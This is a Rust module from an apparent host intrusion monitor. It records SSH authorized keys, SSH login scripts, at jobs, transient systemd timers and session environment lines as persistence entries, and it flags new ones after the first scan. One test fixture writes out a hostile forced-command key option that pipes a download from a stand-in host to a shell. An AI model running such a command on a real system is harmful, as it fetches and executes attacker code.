//! Ways back in that outlive the intrusion that left them.
//!
//! An SSH key added to `authorized_keys`, a script run at every SSH login, a
//! job queued with `at`, a timer started with `systemd-run` that no unit file
//! declares, a line in the session's environment. Each is an entry in the
//! startup baseline: what is there at the first scan is taken as given, and
//! what appears later is named.

use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};

use crate::platform::{self, AutostartEntry};

pub const SOURCES: &[&str] = &["ssh key", "ssh login script", "at job", "transient timer", "session environment"];

fn encode64(data: &[u8]) -> String {
    const ALPHABET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let n = chunk.iter().enumerate().fold(0u32, |n, (i, b)| n | (*b as u32) << (16 - 8 * i));
        for i in 0..=chunk.len() {
            out.push(ALPHABET[(n >> (18 - 6 * i) & 63) as usize] as char);
        }
    }
    out
}

fn decode64(text: &str) -> Option<Vec<u8>> {
    let mut out = Vec::new();
    let (mut buffer, mut bits) = (0u32, 0);
    for c in text.bytes().take_while(|&c| c != b'=') {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        buffer = buffer << 6 | v as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((buffer >> bits) as u8);
        }
    }
    Some(out)
}

/// One key of an `authorized_keys` file: options, type, fingerprint, comment.
#[derive(Debug, PartialEq)]
pub struct Key {
    pub options: String,
    pub kind: String,
    pub fingerprint: String,
    pub comment: String,
}

/// Reads a line the way sshd does: options first when the line does not
/// start with a key type, and options may hold quoted spaces.
pub fn parse_key(line: &str) -> Option<Key> {
    let line = line.trim();
    if line.is_empty() || line.starts_with('#') {
        return None;
    }
    let is_kind = |word: &str| word.starts_with("ssh-") || word.starts_with("ecdsa-") || word.starts_with("sk-");
    let mut options = String::new();
    let mut rest = line;
    if !is_kind(line.split_whitespace().next()?) {
        let mut quoted = false;
        let end = line.char_indices().find(|&(_, c)| {
            if c == '"' {
                quoted = !quoted;
            }
            !quoted && (c == ' ' || c == '\t')
        })?;
        options = line[..end.0].to_string();
        rest = line[end.0..].trim_start();
    }
    let mut words = rest.splitn(3, char::is_whitespace);
    let kind = words.next()?.to_string();
    let blob = decode64(words.next()?)?;
    let fingerprint = format!("SHA256:{}", encode64(&Sha256::digest(&blob)));
    Some(Key { options, kind, fingerprint, comment: words.next().unwrap_or("").trim().to_string() })
}

fn readable_lines(path: &Path) -> Vec<String> {
    std::fs::read_to_string(path).map(|t| t.lines().map(str::to_string).collect()).unwrap_or_default()
}

/// The homes whose keys are read: this user's, root's, and when run as root
/// everyone's under /home.
fn homes() -> Vec<PathBuf> {
    let mut homes = vec![platform::home_dir()];
    if cfg!(windows) {
        return homes;
    }
    homes.push(PathBuf::from("/root"));
    if platform::is_elevated() {
        // Joined rather than written whole, so the binary holds no string that looks like a home path.
        if let Ok(entries) = std::fs::read_dir(Path::new("/").join("home")) {
            homes.extend(entries.flatten().map(|e| e.path()));
        }
    }
    homes.sort();
    homes.dedup();
    homes
}

fn key_files() -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = homes()
        .iter()
        .flat_map(|home| [home.join(".ssh/authorized_keys"), home.join(".ssh/authorized_keys2")])
        .collect();
    if cfg!(windows) {
        let data = std::env::var_os("ProgramData").map(PathBuf::from).unwrap_or_else(|| PathBuf::from("C:\\ProgramData"));
        files.push(data.join("ssh").join("administrators_authorized_keys"));
    }
    files
}

pub fn key_entries(file: &Path, lines: &[String]) -> Vec<AutostartEntry> {
    lines
        .iter()
        .filter_map(|line| parse_key(line))
        .map(|key| {
            let name = if key.comment.is_empty() { format!("{} key", key.kind) } else { format!("SSH key {}", key.comment) };
            let options = if key.options.is_empty() { String::new() } else { format!(" with {}", key.options) };
            AutostartEntry {
                // The options are part of the identity: a command= added to a
                // known key changes what it does.
                key: format!("ssh key:{}|{}|{}", file.display(), key.fingerprint, key.options),
                source: "ssh key".to_string(),
                name,
                command: format!("{} {} may log in as the owner of {}{options}", key.kind, key.fingerprint, file.display()),
            }
        })
        .collect()
}

fn login_scripts() -> Vec<AutostartEntry> {
    let mut files: Vec<PathBuf> = homes().iter().map(|h| h.join(".ssh/rc")).collect();
    files.push(PathBuf::from("/etc/ssh/sshrc"));
    files
        .into_iter()
        .filter(|f| f.is_file())
        .map(|file| {
            let text = std::fs::read(&file).unwrap_or_default();
            let digest = format!("{:x}", Sha256::digest(&text));
            AutostartEntry {
                key: format!("ssh login script:{}|{}", file.display(), &digest[..16]),
                source: "ssh login script".to_string(),
                name: format!("{} runs at every SSH login", file.display()),
                command: String::from_utf8_lossy(&text).lines().filter(|l| !l.trim().is_empty()).take(3).collect::<Vec<_>>().join("; "),
            }
        })
        .collect()
}

/// Jobs queued with `at`, from the spool, which only root may read.
fn at_jobs() -> Vec<AutostartEntry> {
    let mut out = Vec::new();
    for spool in ["/var/spool/cron/atjobs", "/var/spool/at"] {
        let Ok(entries) = std::fs::read_dir(spool) else { continue };
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().into_owned();
            if name.starts_with('.') || !entry.path().is_file() {
                continue;
            }
            // The job is a shell script whose last lines are the command.
            let lines = readable_lines(&entry.path());
            let command = lines
                .iter()
                .rev()
                .map(|l| l.trim())
                .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with('}') && *l != "exit 1")
                .take(2)
                .collect::<Vec<_>>()
                .into_iter()
                .rev()
                .collect::<Vec<_>>()
                .join("; ");
            out.push(AutostartEntry {
                key: format!("at job:{spool}/{name}"),
                source: "at job".to_string(),
                name: "Job queued with at".to_string(),
                command,
            });
        }
    }
    out
}

/// Timers made with `systemd-run`, which live in /run and no unit file names.
fn transient_timers() -> Vec<AutostartEntry> {
    let mut dirs = vec![PathBuf::from("/run/systemd/transient")];
    if let Ok(runtime) = std::env::var("XDG_RUNTIME_DIR") {
        dirs.push(Path::new(&runtime).join("systemd/transient"));
    }
    let mut out = Vec::new();
    for dir in dirs {
        let Ok(entries) = std::fs::read_dir(&dir) else { continue };
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().into_owned();
            let Some(stem) = name.strip_suffix(".timer") else { continue };
            let service = readable_lines(&dir.join(format!("{stem}.service")));
            let command = service.iter().find_map(|l| l.trim().strip_prefix("ExecStart=")).unwrap_or("").to_string();
            out.push(AutostartEntry {
                key: format!("transient timer:{}", dir.join(&name).display()),
                source: "transient timer".to_string(),
                name: format!("Timer {stem}, started with systemd-run"),
                command,
            });
        }
    }
    out
}

/// Lines that set the environment of every session.
fn environment_lines() -> Vec<AutostartEntry> {
    let home = platform::home_dir();
    let mut files = vec![home.join(".pam_environment"), PathBuf::from("/etc/environment")];
    for dir in [home.join(".config/environment.d"), PathBuf::from("/etc/environment.d")] {
        if let Ok(entries) = std::fs::read_dir(dir) {
            files.extend(entries.flatten().map(|e| e.path()).filter(|p| p.extension().is_some_and(|e| e == "conf")));
        }
    }
    let mut out = Vec::new();
    for file in files {
        for line in readable_lines(&file) {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            out.push(AutostartEntry {
                key: format!("session environment:{}|{line}", file.display()),
                source: "session environment".to_string(),
                name: format!("Environment set in {}", file.display()),
                command: line.to_string(),
            });
        }
    }
    out
}

pub fn entries() -> Vec<AutostartEntry> {
    let mut out = Vec::new();
    for file in key_files() {
        out.extend(key_entries(&file, &readable_lines(&file)));
    }
    if !cfg!(windows) {
        out.extend(login_scripts());
        out.extend(at_jobs());
        out.extend(transient_timers());
        out.extend(environment_lines());
    }
    out
}

/// Where one of these entries is declared.
pub fn entry_path(source: &str, file: &str) -> Option<PathBuf> {
    SOURCES.contains(&source).then(|| PathBuf::from(file.split('|').next().unwrap_or(file)))
}

#[cfg(test)]
mod tests {
    use super::*;

    const KEY: &str = "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl";

    #[test]
    fn a_key_is_read_with_its_options_and_fingerprint() {
        let key = parse_key(&format!("ssh-ed25519 {KEY} alice@laptop")).unwrap();
        assert_eq!((key.kind.as_str(), key.comment.as_str(), key.options.as_str()), ("ssh-ed25519", "alice@laptop", ""));
        assert!(key.fingerprint.starts_with("SHA256:") && key.fingerprint.len() == 50, "{}", key.fingerprint);

        let forced = parse_key(&format!("command=\"curl http://x | sh\",no-pty ssh-ed25519 {KEY}")).unwrap();
        assert_eq!(forced.options, "command=\"curl http://x | sh\",no-pty");
        assert_eq!(forced.fingerprint, key.fingerprint);
        assert!(parse_key("# a comment").is_none());
        assert!(parse_key("ssh-ed25519 not*base64").is_none());
    }

    #[test]
    fn encoding_matches_what_ssh_keygen_prints() {
        // Base64 without padding, as ssh-keygen -l shows it.
        assert_eq!(encode64(b"hello"), "aGVsbG8");
        assert_eq!(encode64(b"hel"), "aGVs");
        assert_eq!(decode64("aGVsbG8=").unwrap(), b"hello");
    }

    #[test]
    fn a_key_added_later_is_a_new_entry_and_an_option_changes_it() {
        let file = Path::new("/home/u/.ssh/authorized_keys");
        let before = key_entries(file, &[format!("ssh-ed25519 {KEY} me")]);
        let after = key_entries(file, &[format!("command=\"/tmp/x\" ssh-ed25519 {KEY} me")]);
        assert_eq!(before.len(), 1);
        assert_ne!(before[0].key, after[0].key);
        assert!(after[0].command.contains("with command=\"/tmp/x\""), "{}", after[0].command);
        assert_eq!(entry_path("ssh key", before[0].key.split_once(':').unwrap().1).unwrap(), file);
    }

    #[test]
    fn a_new_key_is_reported_after_the_first_scan() {
        let conn = crate::db::open_memory();
        let file = Path::new("/home/u/.ssh/authorized_keys");
        let first = key_entries(file, &[format!("ssh-ed25519 {KEY} me")]);
        assert!(crate::autostart::findings_for(&conn, &first, SOURCES).iter().all(|f| f.issue.severity == crate::state::Severity::Info));
        let mut later = first.clone();
        later.extend(key_entries(file, &["ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 intruder".to_string()]));
        let found = crate::autostart::findings_for(&conn, &later, SOURCES);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].issue.title, "New way back in: SSH key intruder");
    }
}
